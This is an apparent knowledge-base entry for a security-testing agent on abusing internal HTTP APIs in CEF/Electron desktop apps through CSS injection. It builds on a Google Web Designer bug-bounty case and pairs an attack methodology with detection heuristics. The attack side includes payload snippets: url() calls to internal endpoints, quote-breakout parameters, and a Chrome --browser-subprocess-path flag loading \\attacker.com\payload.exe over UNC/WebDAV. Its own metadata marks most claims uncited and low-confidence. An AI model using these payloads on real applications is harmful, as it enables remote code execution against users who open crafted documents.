---
agent: webapp
version: 1
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 1
claims: 99
single_source_claims: 25
uncited_claims: 74
confidence: low
from_proposal: 20261113-093315.json
---

# CEF/Electron Internal API Abuse via CSS Injection

CEF (Chromium Embedded Framework) and Electron applications often expose internal HTTP REST APIs on custom hostnames (like ninja-shell, localhost with custom ports) to bridge web UI functionality with native desktop capabilities. When CSS injection or other web content injection is possible, attackers can use CSS url() functions or script injection to invoke these internal APIs. If the APIs accept dangerous parameters without proper sanitization—especially those that spawn subprocesses or execute commands—this can lead to remote code execution.

## When this applies

- Desktop applications built with CEF or Electron
- Visual editing tools and IDEs with web-based UI components
- Applications that parse configuration files (JSON, XML) for UI rendering or styling
- Features accepting user-controlled CSS (themes, custom styles, color palettes)
- Apps with internal HTTP APIs for file operations, browser launching, dialog management
- Document/project file formats that include styling or configuration metadata

## Triage signals

- Application built with CEF or Electron framework (check process name, About dialog, or framework indicators)
- Configuration files in JSON/XML format with style or CSS-related fields
- Custom color palettes, themes, or visual customization features
- URL patterns in Developer Tools showing internal hostnames (ninja-shell, app-shell, local-api)
- Internal HTTP endpoints visible in network traces or source code (/api/file, /api/browser, /api/dialog)
- Application spawns Chrome/Chromium processes as part of functionality
- Error messages revealing internal API structure or custom protocol handlers

## Investigation path

### Identify CSS injection vectors

1. Locate configuration files that control UI appearance (workspace configs, project files, theme files) [ca4bd8ad1aaa4e5d-webapp]
2. Examine fields that accept CSS or style definitions:
   - Color palettes (solid colors, gradients)
   - Theme configurations
   - Custom UI element styles
   - Template definitions
3. Test if CSS values are parsed strictly or rendered verbatim [ca4bd8ad1aaa4e5d-webapp]
4. Look for differences in sanitization between simple values (hex colors, RGB) and complex values (gradients, filters, transforms)
5. Common injection pattern:
   ```json
   {
     "customColorPalettes": {
       "color_data": {
         "css": "linear-gradient(red, url(//internal-api/endpoint?param=value))"
       }
     }
   }
   ```

### Enumerate internal API endpoints

1. Use CSS injection to probe for internal hostnames and endpoints [ca4bd8ad1aaa4e5d-webapp]
2. Common internal hostname patterns:
   - ninja-shell (Google Web Designer)
   - localhost with non-standard ports
   - app-shell, local-api, internal-api
3. Common endpoint patterns:
   - /api/file (file operations)
   - /api/browser (browser launching)
   - /api/dialog (dialog management)
   - /api/execute, /api/run (command execution)
4. Test CSS url() function targeting each endpoint:
   ```css
   background: url(//ninja-shell/api/browser?url=test)
   ```
5. Monitor network traffic or use packet capture to observe which requests are made

### Test parameter injection in API endpoints

1. Focus on endpoints that spawn processes or execute commands (browser, execute, run) [ca4bd8ad1aaa4e5d-webapp]
2. Test parameter sanitization by injecting special characters:
   ```
   /api/browser?url="test
   /api/browser?url=test"--flag
   /api/browser?url=test`command`
   ```
3. Look for command-line injection opportunities in parameters that become subprocess arguments [ca4bd8ad1aaa4e5d-webapp]
4. Common injection patterns:
   - Double quote breakout: `url="https://safe.com"` → `url="https://safe.com"--malicious-flag"`
   - Command substitution: backticks, $(), etc.
   - Path injection: ../../../ sequences
5. Test URL-encoding, JSON-escaping, and backslash-escaping variants to bypass filters

### Escalate to remote code execution

1. If command-line injection is confirmed, identify flags/arguments that execute code [ca4bd8ad1aaa4e5d-webapp]
2. For Chrome/Chromium launching:
   - `--browser-subprocess-path=<path>` (executes arbitrary binary as subprocess)
   - `--renderer-cmd-prefix=<command>` (prepends command to renderer launch)
   - `--gpu-launcher=<command>` (executes for GPU process)
3. Test Windows UNC paths for remote code delivery:
   ```
   --browser-subprocess-path=\\attacker.com\payload.exe
   ```
4. UNC paths eliminate need to know victim filesystem structure [ca4bd8ad1aaa4e5d-webapp]
5. Set up WebDAV server to serve payload when Chrome requests the UNC path
6. Combine with `--headless` or `--no-sandbox` flags to reduce visibility/restrictions

### Craft end-to-end exploit in document format

1. Create malicious configuration file with CSS injection payload [ca4bd8ad1aaa4e5d-webapp]
2. Package in application's document format (project file, workspace, ad document)
3. Test delivery via natural workflows:
   - Template downloads
   - Project file sharing
   - Sample/example documents
4. Identify UI interactions that trigger CSS rendering:
   - Opening color picker
   - Applying themes
   - Loading project settings
5. Minimize required user interaction (ideally automatic on file open)

## Common vulnerable patterns

- **Lenient CSS parsing**: Regex matching property names without full syntax validation [ca4bd8ad1aaa4e5d-webapp]
- **Internal API without authentication**: HTTP endpoints accessible from any local context
- **Command-line parameter concatenation**: Building subprocess arguments via string concatenation
- **Insufficient quote sanitization**: Failing to escape or validate double quotes in parameters [ca4bd8ad1aaa4e5d-webapp]
- **UNC path acceptance**: Windows applications accepting UNC paths where local paths expected [ca4bd8ad1aaa4e5d-webapp]

## Proof of impact

- **CSS injection**: Show malicious CSS in configuration file triggers request to internal API
- **API invocation**: Demonstrate internal API endpoint receives attacker-controlled parameters
- **Command injection**: Show injected command-line flags in spawned process
- **Remote code execution**: Execute proof-of-concept payload (e.g., Calculator, reverse shell)
- **Natural workflow**: Demonstrate exploit via normal user workflow (open document, click UI element)
- **Cross-platform impact**: Test on Windows, macOS, Linux if applicable

## Detection ideas

```heuristic
Monitor for Chrome/Chromium processes launched with --browser-subprocess-path argument pointing to UNC paths (\\) or unusual/non-standard locations
```

```heuristic
Alert on configuration files containing url() functions in style/CSS fields, especially those referencing internal hostnames (ninja-shell, localhost, app-shell)
```

```heuristic
Monitor process tree for subprocesses spawned by chrome.exe where parent Chrome was launched with --browser-subprocess-path, especially if subprocess path is network-based
```

```heuristic
Detect CSS gradient definitions or complex CSS values in application configuration files that don't match expected patterns (solid colors, simple gradients)
```

```heuristic
Alert on network requests from application renderer processes to internal HTTP endpoints with command-execution-related paths (/api/execute, /api/run, /api/browser)
```

## Pitfalls

- Not all CEF/Electron apps expose internal HTTP APIs; confirm presence via network inspection before extensive testing
- CSS injection may only render when specific UI elements are accessed; map all features that use injected configuration
- Internal APIs may have different behavior on different platforms (Windows/macOS/Linux); test on target OS
- UNC path execution is Windows-specific; alternative techniques needed for macOS/Linux RCE
- Some apps run with reduced privileges; verify effective user context of spawned processes
- Production apps may have additional protections (code signing, sandboxing) not present in development versions
- Bounty amounts vary significantly even for RCE; Google Web Designer paid $3,500 vs $11,250 for similar bugs from same researcher [ca4bd8ad1aaa4e5d-webapp]

## Related techniques

- CSS injection for data exfiltration
- Template injection in web frameworks
- Command injection via environment variables
- Electron nodeIntegration and contextIsolation bypasses
- XXE in configuration file parsers
- Path traversal to overwrite configuration files

## Real-world cases

- Google Web Designer CSS Injection RCE (Google VRP): CSS gradient definition in gwd_workspace.json color.customColorPalettes field injected url() function invoking ninja-shell internal API /api/browser endpoint. Double quote injection in url parameter enabled --browser-subprocess-path flag injection. Chrome accepted UNC path \\balintmagyar.com\payload.exe for remote code execution via WebDAV. Required opening malicious ad document and clicking Swatches color picker. $3,500 bounty, fixed in version 16.4.0.0711. [ca4bd8ad1aaa4e5d-webapp]

## Takeaways

- In visual editing applications that parse configuration files for UI styling, check if complex CSS values (gradients, transforms, filters) receive the same strict parsing as simple values—regex matching property names is insufficient sanitization [ca4bd8ad1aaa4e5d-webapp]
- When you find CSS injection in a CEF/Electron app, enumerate internal API endpoints (look for custom protocol handlers or internal hostnames like ninja-shell) and test if url() functions in CSS can invoke them [ca4bd8ad1aaa4e5d-webapp]
- On endpoints that spawn subprocesses or launch external applications, test command-line injection by attempting to break out of quoted arguments with " and injecting additional flags—look for flags that accept paths or execute code [ca4bd8ad1aaa4e5d-webapp]
- If code execution requires knowing victim filesystem paths, test whether the application accepts UNC paths (\\hostname\path) to reference remote resources, turning local-only primitives into remote ones on Windows [ca4bd8ad1aaa4e5d-webapp]
- In applications with 'Easy Mode' or simplified workflows, map which UI interactions are most likely and natural for users—chain exploits to these common paths to maximize real-world exploitation likelihood [ca4bd8ad1aaa4e5d-webapp]
- For bug bounties on desktop applications that parse project/document files, investigate the structure of all configuration files (JSON, XML, etc.) saved alongside documents for injection vectors in fields that render to UI [ca4bd8ad1aaa4e5d-webapp]
- When an application uses internal HTTP APIs for bridging web UI to native functionality, systematically test each endpoint's parameters for injection even if the endpoint seems benign—APIs like /api/browser or /api/file often have powerful underlying functionality [ca4bd8ad1aaa4e5d-webapp]

## Open questions

- Why was the bounty significantly lower ($3,500) compared to the author's previous RCE findings ($11,250 and $8,500) in the same application? [ca4bd8ad1aaa4e5d-webapp]
- What other internal ninja-shell API endpoints exist and what parameters do they accept? [ca4bd8ad1aaa4e5d-webapp]
- Are there other CEF-based applications that expose similar internal APIs accessible via CSS injection? [ca4bd8ad1aaa4e5d-webapp]
- What specific input validation was implemented in the fix (version 16.4.0.0711)? [ca4bd8ad1aaa4e5d-webapp]
- Could similar CSS injection to internal API patterns exist in other Electron or CEF applications with visual editing features? [ca4bd8ad1aaa4e5d-webapp]

## Sources

- [ca4bd8ad1aaa4e5d-webapp](https://balintmagyar.com/articles/google-web-designer-css-injection-client-rce)